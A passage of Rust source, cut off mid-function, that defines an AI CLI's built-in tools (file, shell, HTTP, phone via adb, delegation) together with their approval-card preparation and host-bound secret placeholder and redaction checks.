//! The built-in tools: their definitions for the model, what a call would do (for the permission
//! check and the approval card), and running them.
//!
//! Tools that talk to the user or change the CLI itself (`ask_user`, `update_plan`, `get_settings`,
//! `update_settings`, `delegate`) and MCP tools are run by the controller; their definitions are here
//! so the model sees one list.
//!
//! The tools the app has besides these (`get_weather`, `get_time`, `ci_status`, `show`, `add_provider`, and
//! the app's search sources for `web_search`) are in the modules below and run through [`run_with`], which
//! takes what they read from the settings and the secrets ([`Extras`]).

pub mod app_ids;
pub mod ci;
pub mod provider_tool;
pub mod search;
pub mod show;
#[cfg(test)]
pub(crate) mod testserver;
pub mod tz;
pub mod weather;

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::time::Duration;

use serde_json::{Map, Value, json};
use tokio_util::sync::CancellationToken;

use crate::llm::ToolSpec;
use crate::permissions::{ToolKind, resolve};
use crate::secrets::{self, placeholders, redaction};
use crate::settings::Settings;
use crate::theme::{Style, Token, paint};

/// A secret the model may name: its value and where it may go.
#[derive(Clone, Debug)]
pub struct BookEntry {
    pub value: String,
    pub hosts: Vec<String>,
    pub kind: &'static str,
}

/// The secrets as the tools see them; only ids the model may use are in it.
#[derive(Clone, Debug, Default)]
pub struct Book {
    pub entries: BTreeMap<String, BookEntry>,
    /// every value (also those the model may not use), for redaction
    pub all_values: BTreeMap<String, String>,
}

impl Book {
    pub fn ids(&self) -> Vec<String> {
        self.entries.keys().cloned().collect()
    }
    pub fn redact(&self, text: &str) -> String {
        if self.all_values.is_empty() { text.to_string() } else { redaction::redact(text, &self.all_values, false) }
    }
}

pub struct Env<'a> {
    pub cwd: &'a Path,
    pub roots: &'a [PathBuf],
    pub settings: &'a Settings,
    pub book: &'a Book,
    pub client: &'a reqwest::Client,
    pub cancel: &'a CancellationToken,
    /// shows a line of a running command's output; None: nothing is shown while it runs
    pub output: Option<&'a (dyn Fn(&str) + Sync)>,
}

/// What a call would do.
#[derive(Clone, Debug)]
pub struct Prepared {
    pub kind: ToolKind,
    /// what permission rules are matched against
    pub subjects: Vec<String>,
    pub outside: bool,
    pub secret: bool,
    /// the tool line (`src/main.rs`, `$ cargo test`)
    pub summary: String,
    /// the approval card
    pub title: String,
    pub detail: String,
    /// files the call changes (kept before it runs, for /undo)
    pub writes: Vec<PathBuf>,
}

impl Prepared {
    fn new(kind: ToolKind, summary: String) -> Prepared {
        Prepared {
            kind,
            subjects: vec![],
            outside: false,
            secret: false,
            title: summary.clone(),
            summary,
            detail: String::new(),
            writes: vec![],
        }
    }
}

#[derive(Clone, Debug)]
pub struct Output {
    pub content: String,
    pub ok: bool,
    /// one line for the screen
    pub summary: String,
    /// the content came from outside (a web page, an HTTP answer)
    pub external: bool,
}

impl Output {
    pub fn ok(content: String, summary: String) -> Output {
        Output { content, ok: true, summary, external: false }
    }
    pub fn err(msg: impl Into<String>) -> Output {
        let m = msg.into();
        Output { content: format!("Error: {m}"), ok: false, summary: m, external: false }
    }
}

fn obj(props: Value, required: &[&str]) -> Value {
    json!({ "type": "object", "properties": props, "required": required })
}

/// Every tool definition the CLI has (the controller filters by agent, mode and settings).
pub fn specs() -> Vec<ToolSpec> {
    let t = |name: &str, description: &str, parameters: Value| ToolSpec { name: name.into(), description: description.into(), parameters };
    vec![
        t(
            "read_file",
            "Read a text file. Lines are numbered. Use offset/limit (1-based lines) for long files.",
            obj(
                json!({ "path": {"type":"string"}, "offset": {"type":"integer","minimum":1}, "limit": {"type":"integer","minimum":1} }),
                &["path"],
            ),
        ),
        t(
            "list_dir",
            "List a folder (folders end with /).",
            obj(json!({ "path": {"type":"string","description":"default: the working folder"} }), &[]),
        ),
        t(
            "glob",
            "Find files by a glob pattern (e.g. src/**/*.rs), newest first. .gitignore is respected.",
            obj(json!({ "pattern": {"type":"string"}, "path": {"type":"string"} }), &["pattern"]),
        ),
        t(
            "grep",
            "Search file contents with a regular expression. Returns path:line: text.",
            obj(
                json!({ "pattern": {"type":"string"}, "path": {"type":"string"}, "glob": {"type":"string","description":"only files matching, e.g. *.rs"}, "ignore_case": {"type":"boolean"} }),
                &["pattern"],
            ),
        ),
        t(
            "write_file",
            "Create or overwrite a whole file. Prefer edit_file for changes to an existing file.",
            obj(json!({ "path": {"type":"string"}, "content": {"type":"string"} }), &["path", "content"]),
        ),
        t(
            "edit_file",
            "Replace text in a file. old_string must appear exactly once unless replace_all is true; include enough surrounding lines to make it unique.",
            obj(
                json!({ "path": {"type":"string"}, "old_string": {"type":"string"}, "new_string": {"type":"string"}, "replace_all": {"type":"boolean"} }),
                &["path", "old_string", "new_string"],
            ),
        ),
        t(
            "run_command",
            "Run a shell command in the working folder and return its exit code and output. Do not start servers that never end here; never wait with a fixed sleep. A secret goes in as {{secret:ID}} in the command or as the environment variable AINUM_SECRET_<ID> when listed in secrets.",
            obj(
                json!({ "command": {"type":"string"}, "timeout_seconds": {"type":"integer"}, "secrets": {"type":"array","items":{"type":"string"}} }),
                &["command"],
            ),
        ),
        t(
            "http_request",
            "Send an HTTP request (like curl) and return the status, headers and body. A secret goes in as {{secret:ID}} in the URL after the host, a header value, or the body; it may only go to the hosts bound to it.",
            obj(
                json!({ "method": {"type":"string"}, "url": {"type":"string"}, "headers": {"type":"object","additionalProperties":{"type":"string"}}, "body": {"type":"string"}, "json": {}, "timeout_seconds": {"type":"integer"} }),
                &["url"],
            ),
        ),
        t(
            "web_search",
            "Search the web. Use only when the answer needs current or external information.",
            obj(json!({ "query": {"type":"string"} }), &["query"]),
        ),
        t("get_weather", "Get the current weather for a city or place name.", obj(json!({ "location": {"type":"string"} }), &["location"])),
        t(
            "get_time",
            "Get the current date and time. timezone is an IANA name such as Asia/Tokyo; omit it for the device time zone.",
            obj(json!({ "timezone": {"type":"string"} }), &[]),
        ),
        t(
            "ci_status",
            "Read GitHub Actions of a repository (the working folder's GitHub repository unless repository says otherwise), read only. Without run_id it lists the newest runs of a branch (all branches when branch is omitted); with run_id it lists the jobs of that run, with the steps that failed. Use it to say whether a push is green on every platform, instead of asking the user to copy a log.",
            obj(
                json!({ "repository": {"type":"string"}, "branch": {"type":"string"}, "limit": {"type":"integer"}, "run_id": {"type":"integer"} }),
                &[],
            ),
        ),
        t(
            "show",
            "Show a page to the user inside the chat: a card with a button that opens it right there (it runs in a sandbox). Give exactly one of: html (a whole page, with its style and script written in it), svg (a picture), path (a file or a folder of the working folder: .html, .svg or a picture, or a folder that has an index.html; the style, script and pictures beside it are served too), or port (a program of this computer that serves a page on 127.0.0.1:port, 1024-65535, such as a web server or a viewer you started: a command of run_command ends when it returns, so what must keep running has to be started so that it keeps running). url_path is the address below the port (default /). title names the card. Use it to show what you made instead of asking the user to open it.",
            obj(
                json!({ "html": {"type":"string"}, "svg": {"type":"string"}, "path": {"type":"string"}, "port": {"type":"integer"}, "url_path": {"type":"string"}, "title": {"type":"string"} }),
                &[],
            ),
        ),
        t(
            "add_provider",
            "Add a new online provider with an OpenAI-compatible API (base_url is everything before /chat/completions, e.g. https://api.example.com/v1). The user is shown the name, address and models and the provider is saved only if they approve. It cannot change a provider that already exists, and it has no field for an API key: after it is added, tell the user to store the API key (on the app's settings screen, by choosing the provider, or with `ainum secrets set <id>` in a terminal).",
            obj(
                json!({ "name": {"type":"string"}, "base_url": {"type":"string"}, "models": {"type":"array","items":{"type":"string"},"minItems":1,"maxItems":provider_tool::MAX_MODELS}, "tools": {"type":"boolean"} }),
                &["name", "base_url", "models"],
            ),
        ),
        t(
            "phone",
            "Operate a phone connected to this PC through adb (by USB, or over Wi-Fi as IP:5555). device names one of the devices `adb devices` lists (omit it when only one is connected; use action devices to see them). actions: devices lists the connected phones; screencap returns a screenshot saved to the working folder; tap taps at x,y (screen pixels, top-left origin); input types text; key presses a key by its adb keycode (82=Enter, 26=Power, 24=VolumeUp, 25=VolumeDown, 3=Home, 4=Back, 187=Menu, 224=Search, 217=Notification); shell runs one shell command on the phone and returns its output. The app runs the matching adb command on the PC with the user's own rights; nothing is sent to the phone except exactly this action.",
            obj(
                json!({ "action": {"type":"string","enum":["devices","screencap","tap","input","key","shell"]}, "device": {"type":"string"}, "x": {"type":"integer"}, "y": {"type":"integer"}, "text": {"type":"string"}, "keycode": {"type":"integer"}, "command": {"type":"string"} }),
                &["action"],
            ),
        ),
        t(
            "ask_user",
            "Ask the user a question and wait for the answer. Give options when there are a few clear choices; multi_select lets the user pick several (the answer lists them separated by commas); allow_free_input false takes only the options (the user's own words are taken otherwise).",
            obj(
                json!({ "question": {"type":"string"}, "options": {"type":"array","items":{"type":"string"}}, "multi_select": {"type":"boolean"}, "allow_free_input": {"type":"boolean"} }),
                &["question"],
            ),
        ),
        t(
            "update_plan",
            "Show the user your plan as a checklist and keep it current. Statuses: pending, in_progress, completed.",
            obj(
                json!({ "items": {"type":"array","items": obj(json!({ "step": {"type":"string"}, "status": {"type":"string","enum":["pending","in_progress","completed"]} }), &["step","status"])} }),
                &["items"],
            ),
        ),
        t(
            "get_settings",
            "Read the settings that can be changed from the chat, the models, and the secret ids you may use (never their values).",
            obj(json!({}), &[]),
        ),
        t(
            "update_settings",
            "Propose changes to settings (1 to 6). Nothing changes until the user approves.",
            obj(
                json!({ "changes": {"type":"array","minItems":1,"maxItems":6,"items": obj(json!({ "key": {"type":"string"}, "value": {} }), &["key","value"])} }),
                &["changes"],
            ),
        ),
        t(
            "delegate",
            "Coding mode: hand a big job to the developer models. Split it into small tasks; plan is a Mermaid flowchart (an arrow a --> b means b needs a's result). To fix a result, call again with revise. phase \"investigate\": each developer reports on its part and nothing is written; phase \"build\": each writes its part (given its own report when the task id is the same). workers is how many parts run at the same time.",
            obj(
                json!({
                    "phase": {"type":"string","enum":["investigate","build"]},
                    "workers": {"type":"integer","minimum":1,"description":"parts that run at the same time"},
                    "plan": {"type":"string","description":"Mermaid flowchart TD; one node id[\"title\"] per task"},
                    "summary": {"type":"string","description":"what every task must agree on: names, signatures, data formats"},
                    "tasks": {"type":"array","items": obj(json!({ "id": {"type":"string"}, "title": {"type":"string"}, "instructions": {"type":"string"}, "depends_on": {"type":"array","items":{"type":"string"}}, "files": {"type":"array","items":{"type":"string"}} }), &["id","title","instructions"])},
                    "revise": obj(json!({ "id": {"type":"string","description":"a result id such as d3"}, "feedback": {"type":"string"} }), &["id","feedback"]),
                }),
                &[],
            ),
        ),
    ]
}

fn s<'a>(a: &'a Map<String, Value>, k: &str) -> Option<&'a str> {
    a.get(k).and_then(Value::as_str)
}

fn need<'a>(a: &'a Map<String, Value>, k: &str) -> Result<&'a str, String> {
    s(a, k).filter(|v| !v.is_empty()).ok_or_else(|| format!("missing argument {k}"))
}

/// A path for the screen and the model: relative to the working folder when inside it, with `/` as the
/// separator on every OS (the same text on Windows, and the model writes it back as it is).
pub fn shown_path(cwd: &Path, p: &Path) -> String {
    let text = p
        .strip_prefix(cwd)
        .map(|r| if r.as_os_str().is_empty() { ".".into() } else { r.display().to_string() })
        .unwrap_or_else(|_| p.display().to_string());
    if cfg!(windows) { text.replace('\\', "/") } else { text }
}

fn path_of(env: &Env, a: &Map<String, Value>, key: &str, default_cwd: bool) -> Result<PathBuf, String> {
    match s(a, key).filter(|p| !p.trim().is_empty()) {
        Some(p) => Ok(resolve(env.cwd, p.trim())),
        None if default_cwd => Ok(env.cwd.to_path_buf()),
        None => Err(format!("missing argument {key}")),
    }
}

fn inside(env: &Env, p: &Path) -> bool {
    env.roots.iter().any(|r| p.starts_with(r))
}

/// A unified diff of [old] → [new] for the approval card, coloured, at most [max] lines.
pub fn diff(old: &str, new: &str, max: usize) -> String {
    let d = similar::TextDiff::from_lines(old, new);
    let mut out = vec![];
    for hunk in d.unified_diff().context_radius(2).iter_hunks() {
        out.push(paint(&hunk.header().to_string(), Style::fg(Token::Faint)));
        for change in hunk.iter_changes() {
            let line = change.value().trim_end_matches('\n');
            out.push(match change.tag() {
                similar::ChangeTag::Delete => paint(&format!("- {line}"), Style::fg(Token::Red)),
                similar::ChangeTag::Insert => paint(&format!("+ {line}"), Style::fg(Token::Green)),
                similar::ChangeTag::Equal => paint(&format!("  {line}"), Style::fg(Token::Faint)),
            });
        }
    }
    if out.len() > max {
        let more = out.len() - max;
        out.truncate(max);
        out.push(paint(&format!("… {more} more lines"), Style::fg(Token::Faint)));
    }
    out.join("\n")
}

/// (+added, -removed) lines.
pub fn diff_counts(old: &str, new: &str) -> (usize, usize) {
    let d = similar::TextDiff::from_lines(old, new);
    let mut add = 0;
    let mut del = 0;
    for c in d.iter_all_changes() {
        match c.tag() {
            similar::ChangeTag::Insert => add += 1,
            similar::ChangeTag::Delete => del += 1,
            _ => {}
        }
    }
    (add, del)
}

/// [text] cut to [max] characters, keeping the start and the end.
pub fn clip_middle(text: &str, max: usize) -> String {
    let n = text.chars().count();
    if n <= max {
        return text.to_string();
    }
    let head = max * 2 / 3;
    let tail = max - head;
    let h: String = text.chars().take(head).collect();
    let t: String = text.chars().skip(n - tail).collect();
    format!("{h}\n[… {} characters left out …]\n{t}", n - max)
}

fn edited(content: &str, a: &Map<String, Value>) -> Result<(String, usize), String> {
    let old = s(a, "old_string").ok_or("missing argument old_string")?;
    let new = s(a, "new_string").ok_or("missing argument new_string")?;
    if old.is_empty() {
        return Err("old_string is empty (write new files with write_file)".into());
    }
    if old == new {
        return Err("old_string and new_string are the same".into());
    }
    let count = content.matches(old).count();
    let all = a.get("replace_all").and_then(Value::as_bool).unwrap_or(false);
    match count {
        0 => {
            let hint = if content.contains(old.trim()) { " (whitespace or line breaks around it differ)" } else { "" };
            Err(format!("old_string was not found in the file{hint}. Check the current content with read_file"))
        }
        n if n > 1 && !all => {
            Err(format!("old_string appears {n} times. Add surrounding lines to make it unique, or set replace_all to true"))
        }
        n => Ok((if all { content.replace(old, new) } else { content.replacen(old, new, 1) }, n)),
    }
}

fn read_text(path: &Path) -> Result<String, String> {
    let bytes = std::fs::read(path).map_err(|e| format!("cannot read {}: {e}", path.display()))?;
    if bytes.iter().take(8192).any(|b| *b == 0) {
        return Err(format!("{} is not a text file (binary)", path.display()));
    }
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// What a call of a built-in tool would do; Err is told to the model.
pub fn prepare(name: &str, a: &Map<String, Value>, env: &Env) -> Result<Prepared, String> {
    match name {
        "read_file" | "list_dir" | "glob" | "grep" => {
            let p = path_of(env, a, "path", name != "read_file")?;
            let mut prep = Prepared::new(ToolKind::Read, String::new());
            prep.summary = match name {
                "glob" => format!("{} in {}", need(a, "pattern")?, shown_path(env.cwd, &p)),
                "grep" => format!("/{}/ in {}", need(a, "pattern")?, shown_path(env.cwd, &p)),
                _ => shown_path(env.cwd, &p),
            };
            prep.title = format!("Read {}", p.display());
            prep.outside = !inside(env, &p);
            prep.subjects = vec![p.display().to_string()];
            Ok(prep)
        }
        "write_file" | "edit_file" => {
            let p = path_of(env, a, "path", false)?;
            let shown = shown_path(env.cwd, &p);
            let old = if p.exists() { read_text(&p)? } else { String::new() };
            let new = if name == "write_file" {
                s(a, "content").ok_or("missing argument content")?.to_string()
            } else {
                if !p.exists() {
                    return Err(format!("{shown} does not exist (write new files with write_file)"));
                }
                edited(&old, a)?.0
            };
            let (add, del) = diff_counts(&old, &new);
            let mut prep = Prepared::new(ToolKind::Write, format!("{shown} (+{add} -{del})"));
            prep.title = if p.exists() { format!("Overwrite {shown} (+{add} -{del})") } else { format!("Create {shown} ({add} lines)") };
            prep.detail = diff(&old, &new, 80);
            prep.outside = !inside(env, &p);
            prep.subjects = vec![shown.clone(), p.display().to_string()];
            prep.writes = vec![p];
            Ok(prep)
        }
        "run_command" => {
            let cmd = need(a, "command")?;
            let ids = secret_ids_for_command(a);
            check_secret_ids(&ids, env.book)?;
            let timeout = command_timeout(a, env.settings);
            let mut prep = Prepared::new(ToolKind::Command, format!("$ {}", one_line(cmd, 120)));
            prep.title = format!("$ {cmd}");
            prep.detail = format!("In: {}  up to {timeout}s", env.cwd.display());
            if !ids.is_empty() {
                prep.detail.push_str(&format!("\nSecrets: {}", ids.join(", ")));
            }
            prep.secret = !ids.is_empty();
            prep.subjects = vec![cmd.to_string()];
            Ok(prep)
        }
        "http_request" => {
            let url = need(a, "url")?;
            let method = s(a, "method").unwrap_or("GET").to_uppercase();
            let ids = http_secret_ids(a);
            check_secret_ids(&ids, env.book)?;
            if !ids.is_empty() {
                check_secret_destination(url, &ids, env)?;
            }
            let host = reqwest::Url::parse(url).ok().and_then(|u| u.host_str().map(str::to_string)).unwrap_or_default();
            let mut prep = Prepared::new(ToolKind::Network, format!("{method} {}", one_line(url, 100)));
            prep.title = format!("{method} {url}");
            if let Some(Value::Object(h)) = a.get("headers") {
                for (k, v) in h {
                    prep.detail.push_str(&format!("{k}: {}\n", v.as_str().unwrap_or("")));
                }
            }
            if let Some(b) = s(a, "body").map(str::to_string).or_else(|| a.get("json").map(|j| j.to_string())) {
                prep.detail.push_str(&clip_middle(&b, 1200));
            }
            if !ids.is_empty() {
                prep.detail.push_str(&format!("\nSecrets: {} (values are not shown here either)", ids.join(", ")));
            }
            prep.secret = !ids.is_empty();
            prep.subjects = vec![host, url.to_string()];
            Ok(prep)
        }
        "web_search" => {
            let q = need(a, "query")?;
            Ok(Prepared::new(ToolKind::Interaction, format!("\"{}\"", one_line(q, 80))))
        }
        "get_weather" => {
            let l = s(a, "location").map(str::trim).filter(|l| !l.is_empty()).ok_or("weather location is blank")?;
            Ok(Prepared::new(ToolKind::Interaction, one_line(l, 80)))
        }
        "get_time" => {
            let zone = s(a, "timezone").map(str::trim).filter(|z| !z.is_empty()).unwrap_or("local time");
            Ok(Prepared::new(ToolKind::Interaction, one_line(zone, 80)))
        }
        // reads GitHub only, with a token the model never sees and cannot send elsewhere: nothing to approve
        "ci_status" => {
            ci::check(a)?;
            let repo = s(a, "repository").map(str::trim).filter(|r| !r.is_empty()).unwrap_or("this repository");
            let mut summary = repo.to_string();
            if let Some(id) = a.get("run_id").and_then(Value::as_f64) {
                summary.push_str(&format!(" run {}", id as i64));
            } else if let Some(b) = s(a, "branch").map(str::trim).filter(|b| !b.is_empty()) {
                summary.push_str(&format!(" ({b})"));
            }
            let mut prep = Prepared::new(ToolKind::Interaction, one_line(&summary, 100));
            prep.subjects = vec![repo.to_string()];
            Ok(prep)
        }
        // only puts a card in the reply: the page opens when the user presses its button
        "show" => {
            show::check(a)?;
            Ok(Prepared::new(ToolKind::Interaction, one_line(&show::summary(a), 100)))
        }
        // a settings change: always shown to the user first
        "add_provider" => Ok(provider_tool::prepare(&provider_tool::ProviderDraft::parse(a)?)),
        crate::runner::session::NAME => {
            let action = need(a, "action")?.trim();
            if !crate::runner::session::ACTIONS.contains(&action) {
                return Err(format!("action must be one of {}", crate::runner::session::ACTIONS.join(" / ")));
            }
            let session = s(a, "session").unwrap_or("").trim();
            match action {
                // starting a program and typing into one are judged like a command
                "start" | "send" => {
                    let ids = crate::runner::session::secret_ids(a);
                    check_secret_ids(&ids, env.book)?;
                    let text = if action == "start" { need(a, "command")? } else { s(a, "input").unwrap_or("") };
                    let summary = if action == "start" {
                        format!("start: $ {}", one_line(text, 110))
                    } else if text.is_empty() {
                        format!("{session}: keys")
                    } else {
                        format!("{session}: {}", one_line(text, 110))
                    };
                    let mut prep = Prepared::new(ToolKind::Command, summary);
                    prep.title = if action == "start" {
                        format!("Start a session: $ {text}")
                    } else {
                        format!("Type into session {session}: {text}")
                    };
                    prep.detail = "In: the app's Linux environment".into();
                    if !ids.is_empty() {
                        prep.detail.push_str(&format!("\nSecrets: {}", ids.join(", ")));
                    }
                    prep.secret = !ids.is_empty();
                    prep.subjects = vec![text.to_string()];
                    Ok(prep)
                }
                // reading, stopping and listing change nothing
                _ => Ok(Prepared::new(ToolKind::Read, if session.is_empty() { action.to_string() } else { format!("{action} {session}") })),
            }
        }
        "phone" => {
            let action = need(a, "action")?;
            if !["devices", "screencap", "tap", "input", "key", "shell"].contains(&action) {
                return Err("action must be one of devices / screencap / tap / input / key / shell".into());
            }
            let device = s(a, "device").unwrap_or("");
            let mut prep = Prepared::new(
                ToolKind::Command,
                format!("adb {action}{}", if device.is_empty() { String::new() } else { format!(" -s {device}") }),
            );
            prep.title = format!("Operate the phone (adb {action})");
            prep.detail =
                format!("Device: {}  on: the phone connected through adb", if device.is_empty() { "the connected device" } else { device });
            prep.subjects = vec![format!("adb {action}")];
            Ok(prep)
        }
        other => Err(format!("there is no tool named {other}")),
    }
}

fn one_line(text: &str, max: usize) -> String {
    let flat = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if flat.chars().count() <= max { flat } else { format!("{}…", flat.chars().take(max).collect::<String>()) }
}

fn command_timeout(a: &Map<String, Value>, settings: &Settings) -> u64 {
    a.get("timeout_seconds")
        .and_then(Value::as_u64)
        .unwrap_or(settings.limits.command_timeout_secs)
        .clamp(1, settings.limits.command_max_timeout_secs.max(1))
}

fn secret_ids_for_command(a: &Map<String, Value>) -> Vec<String> {
    let mut ids = placeholders::ids_in(s(a, "command").unwrap_or(""));
    if let Some(Value::Array(list)) = a.get("secrets") {
        for v in list.iter().filter_map(Value::as_str) {
            let id = v.trim().to_lowercase();
            if !ids.contains(&id) {
                ids.push(id);
            }
        }
    }
    ids
}

fn http_secret_ids(a: &Map<String, Value>) -> Vec<String> {
    let mut text = s(a, "url").unwrap_or("").to_string();
    if let Some(Value::Object(h)) = a.get("headers") {
        for (k, v) in h {
            text.push_str(k);
            text.push_str(v.as_str().unwrap_or(""));
        }
    }
    text.push_str(s(a, "body").unwrap_or(""));
    if let Some(j) = a.get("json") {
        text.push_str(&j.to_string());
    }
    placeholders::ids_in(&text)
}

fn check_secret_ids(ids: &[String], book: &Book) -> Result<(), String> {
    let missing: Vec<&String> = ids.iter().filter(|id| !book.entries.contains_key(*id)).collect();
    if missing.is_empty() {
        return Ok(());
    }
    let known = book.ids();
    Err(format!(
        "secret {} cannot be used (it does not exist, or settings keep it from the model). Usable ids: {}",
        missing.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", "),
        if known.is_empty() { "none".to_string() } else { known.join(", ") }
    ))
}

/// A secret may be in the URL only after the host, and the host must be bound to every secret used.
fn check_secret_destination(url: &str, ids: &[String], env: &Env) -> Result<(), String> {
    let authority_end = url.find("://").map(|i| i + 3).map(|start| start + url[start..].find(['/', '?', '#']).unwrap_or(url.len() - start));
    if let Some(end) = authority_end
        && placeholders::has_any(&url[..end])
    {
        return Err("a secret cannot go in the host name or scheme (only the path, query, header values or body)".into());
    }
    let final_url = placeholders::substitute(url, |_| Some("x".into()));
    for id in ids {
        let entry = &env.book.entries[id];
        if let Some(problem) = secrets::hosts::problem(&final_url, &entry.hosts, env.settings.permissions.http_allow_insecure) {
            return Err(format!("{id}: {problem}"));
        }
    }
    Ok(())
}

/// Runs a built-in tool that [prepare] accepted.
pub async fn run(name: &str, a: &Map<String, Value>, env: &Env<'_>) -> Output {
    match name {
        "read_file" => read_file(a, env),
        "list_dir" => list_dir(a, env),
        "glob" => glob(a, env),
        "grep" => grep(a, env),
        "write_file" => write_file(a, env),
        "edit_file" => edit_file(a, env),
        "run_command" => run_command(a, env, &crate::runner::Place::Host).await,
        "http_request" => http_request(a, env).await,
        "web_search" => web_search(a, env).await,
        "phone" => phone(a, env).await,
        other => Output::err(format!("there is no tool named {other}")),
    }
}

/// What the tools of the app read besides [Env]: their settings, and the secrets they use.
#[derive(Clone, Debug)]
pub struct Extras {
    pub search: search::SearchConfig,
    pub weather: weather::WeatherConfig,
    pub ci: ci::CiConfig,
    pub show: show::ShowConfig,
    /// the user's `settings.toml`, which `add_provider` adds to
    pub settings_file: PathBuf,
    /// where `run_command` and `shell_session` run a command (this computer, the Android app's Linux
    /// environment, or the app's container)
    pub place: crate::runner::Place,
    /// what the app's settings allow for a `shell_session`
    pub sessions: crate::runner::session::SessionSettings,
    /// the app's `shellEnabled`: off, the Linux environment's sessions are not offered
    pub shell_enabled: bool,
    /// the app's `shellConfirm`: the user approves every start of a session and every input
    pub shell_confirm: bool,
}

impl Extras {
    /// From the settings, the user's settings file as it is written ([user_doc]: the file as JSON, Null when
    /// there is none), the working folder [cwd] (for the repository `ci_status` reads), the session's own
    /// folder for pages ([pages_dir]), and [secret], which looks a secret's value up by id.
    pub fn load(
        settings: &Settings,
        user_doc: &Value,
        cwd: &Path,
        pages_dir: PathBuf,
        settings_file: PathBuf,
        secret: &dyn Fn(&str) -> Option<String>,
    ) -> Extras {
        let gui = user_doc.get(crate::settings_text::APP_TABLE).filter(|g| g.is_object());
        let flag = |key: &str, fallback: bool| gui.and_then(|g| g.get(key)).and_then(Value::as_bool).unwrap_or(fallback);
        Extras {
            search: search::SearchConfig::load(settings, user_doc, secret),
            weather: weather::WeatherConfig::default(),
            ci: ci::CiConfig::load(user_doc, cwd, secret),
            show: show::ShowConfig::load(user_doc, pages_dir),
            settings_file,
            place: crate::runner::Place::decide(gui, cwd, crate::runner::proot::ProotEnv::detect(), crate::runner::gui_workspace()),
            sessions: crate::runner::session::SessionSettings::from_gui(gui.unwrap_or(&Value::Null)),
            shell_enabled: flag("shellEnabled", true),
            shell_confirm: flag("shellConfirm", false),
        }
    }
}

/// What [run_with] did.
#[derive(Clone, Debug)]
pub struct Ran {
    pub out: Output,
    /// a page to put on the user's screen (`show`): the app-server sends it as `turn/page`
    pub page: Option<show::ShownPage>,
    /// a provider that was added to the settings file (`add_provider`): the controller adds it to the
    /// settings it holds, so it can be chosen at once
    pub provider: Option<crate::provider::ProviderConfig>,
}

/// Runs a built-in tool that [prepare] accepted (and the user approved, when it asked): the app's tools
/// here, every other one through [run].
pub async fn run_with(name: &str, a: &Map<String, Value>, env: &Env<'_>, ex: &Extras) -> Ran {
    let plain = |out: Output| Ran { out, page: None, provider: None };
    match name {
        "web_search" => {
            let q = s(a, "query").unwrap_or("").trim();
            if q.is_empty() {
                return plain(Output::err("query is empty"));
            }
            plain(search::run(q, &ex.search, env.client).await)
        }
        "get_weather" => plain(weather::run_weather(s(a, "location").unwrap_or("").trim(), &ex.weather, env.client).await),
        "get_time" => plain(weather::run_time(s(a, "timezone"), chrono::Utc::now())),
        "ci_status" => plain(ci::run(a, &ex.ci, env.client).await),
        "show" => {
            let (out, page) = show::run(a, &ex.show, env.cwd, env.roots);
            Ran { out, page, provider: None }
        }
        "add_provider" => {
            let draft = match provider_tool::ProviderDraft::parse(a) {
                Ok(d) => d,
                Err(e) => return plain(Output::err(e)),
            };
            let others: Vec<String> = env.settings.providers.iter().map(|p| p.id.clone()).collect();
            match provider_tool::add(&ex.settings_file, &draft, &others) {
                Ok(id) => {
                    let provider = crate::settings::read_toml(&ex.settings_file)
                        .ok()
                        .flatten()
                        .and_then(|v| v.get("providers").and_then(Value::as_array).cloned())
                        .and_then(|list| list.into_iter().find(|p| p.get("id").and_then(Value::as_str) == Some(id.as_str())))
                        .and_then(|p| serde_json::from_value(p).ok());
                    Ran { out: provider_tool::answer(&draft, Ok(id)), page: None, provider }
                }
                Err(e) => plain(provider_tool::answer(&draft, Err(format!("the provider could not be saved: {e:#}")))),
            }
        }
        "run_command" => plain(run_command(a, env, &ex.place).await),
        crate::runner::session::NAME => plain(shell_session(a, env, ex).await),
        _ => plain(run(name, a, env).await),
    }
}

/// Whether `shell_session` can be offered: the sessions run only in the Android app's Linux environment,
/// and only while the app's setting keeps that environment on.
pub fn sessions_available(ex: &Extras) -> bool {
    ex.shell_enabled && matches!(ex.place, crate::runner::Place::Proot { .. })
}

/// The definition of `shell_session`, with the limits of the app's settings and the secrets the model may
/// write as placeholders (ids and hosts, never values).
pub fn shell_session_spec(ex: &Extras, book: &Book) -> ToolSpec {
    let usable: Vec<(String, Vec<String>)> = book.entries.iter().map(|(id, e)| (id.clone(), e.hosts.clone())).collect();
    crate::runner::session::spec(&ex.sessions, ex.shell_confirm, &usable)
}

/// `shell_session` in the Android app's Linux environment; anywhere else it says why it cannot run.
async fn shell_session(a: &Map<String, Value>, env: &Env<'_>, ex: &Extras) -> Output {
    let crate::runner::Place::Proot { env: proot, settings } = &ex.place else {
        return Output::err("shell sessions run only in the Android app's Linux environment");
    };
    let value_of = |id: &str| env.book.entries.get(id).map(|e| e.value.clone());
    let ctx = crate::runner::session::Context { settings: &ex.sessions, value_of: &value_of, cancel: env.cancel };
    let answer = crate::runner::session::call(a, proot, settings, &ctx).await;
    Output { content: env.book.redact(&answer.content), ok: answer.ok, summary: env.book.redact(&answer.summary), external: false }
}

/// Whether [agent] is offered [tool], as the app offers its tools: the weather to the general chat, the
/// time to the general chat and research, `add_provider`, `show` and `ci_status` to every agent (each
/// when its setting is on), every other tool by the agent's own list.
pub fn offered(agent: &crate::agents::Agent, tool: &str, ex: &Extras) -> bool {
    match tool {
        "get_weather" => agent.id == crate::agents::GENERAL.id,
        "get_time" => agent.id == crate::agents::GENERAL.id || agent.id == crate::agents::RESEARCH.id,
        "add_provider" | "ci_status" => true,
        "show" => ex.show.enabled,
        "web_search" => ex.search.enabled && agent.allows(tool),
        // a session is a command that keeps running: offered where commands are
        crate::runner::session::NAME => sessions_available(ex) && agent.allows("run_command"),
        _ => agent.allows(tool),
    }
}

fn read_file(a: &Map<String, Value>, env: &Env) -> Output {
    let p = match path_of(env, a, "path", false) {
        Ok(p) => p,
        Err(e) => return Output::err(e),
    };
    if p.is_dir() {
        return Output::err(format!("{} is a folder (use list_dir)", p.display()));
    }
    let text = match read_text(&p) {
        Ok(t) => t,
        Err(e) => return Output::err(e),
    };
    let total = text.lines().count();
    let offset = a.get("offset").and_then(Value::as_u64).unwrap_or(1).max(1) as usize;
    let limit = a.get("limit").and_then(Value::as_u64).map(|n| n as usize).unwrap_or(env.settings.limits.read_default_lines);
    let mut out = String::new();
    let mut shown = 0;
    for (i, line) in text.lines().enumerate().skip(offset - 1).take(limit) {
